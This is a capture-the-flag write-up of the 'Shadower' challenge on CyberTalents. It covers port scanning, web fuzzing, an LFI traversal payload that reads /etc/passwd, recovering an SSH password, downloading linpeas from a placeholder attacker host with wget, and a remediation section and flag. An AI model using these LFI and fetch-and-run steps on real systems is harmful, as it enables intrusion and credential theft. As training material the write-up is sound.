# Shadower

| Field | Details |
| :--- | :--- |
| **Platform** | CyberTalents |
| **Category** |  |
| **Difficulty** | Medium |

---

## Overview

Enumerated the target's ports and web paths, used an LFI parameter to find a hidden file containing multi-layered Base64 credentials for SSH access, and identified a writable `/etc/passwd` path for privilege escalation.

---

## Reconnaissance & Approach

Started with a full TCP port scan to see what's exposed, then moved to directory fuzzing on HTTP since `/index.html` only showed the default Apache page. Spotting `/index.php` with a `view` parameter led to testing path traversal/LFI and checking page comments for clues.

---

## Exploitation / Solution Steps

1. **Port and directory enumeration:** Ran a full TCP port scan (`22` SSH and `80` HTTP open), then fuzzed web paths with `ffuf` using `common.txt` and found `/index.php`:

   ```bash
   nmap <ip> -T5 -p-
   ffuf -u http://<ip>/FUZZ -w /usr/share/wordlist/dirb/common.txt
   ```

2. **LFI check and credential discovery:** Tested `/index.php/?view=` with `../../../etc/passwd` to pull user info (spotting `john`), checked a comment on the contact page referencing `my0wns3cr3t.sec`, read that file, and decoded its nested Base64 layers to get `john`'s password (`B100dyPa$$w0rd`):

   ```text
   /index.php/?view=../../../etc/passwd
   my0wns3cr3t.sec
   ```


3. **SSH login:** Connected over SSH as `john`:

   ```bash
   ssh john@<ip>
   ```

4. **Privilege escalation enumeration:** Served `linpeas.sh` over HTTP from the local machine, pulled it onto the target, and made it executable, finding writable permissions on `/etc/passwd` for privilege escalation:

   ```bash
   python -m http.server 80
   ```

   ```bash
   wget http://<attacker_ip>/linpeas.sh
   chmod +x linpeas.sh
   ```


---

## Remediation / Key Takeaway

Sanitize and restrict file inclusion inputs (`view`), keep sensitive files and secrets out of web-accessible directories and HTML comments, and lock down file permissions on `/etc/passwd`.

---

## Flag

<details>
<summary>🚩 Reveal Flag</summary>

```text
6199b2f763edf25c1f161b275375c100
```

</details>
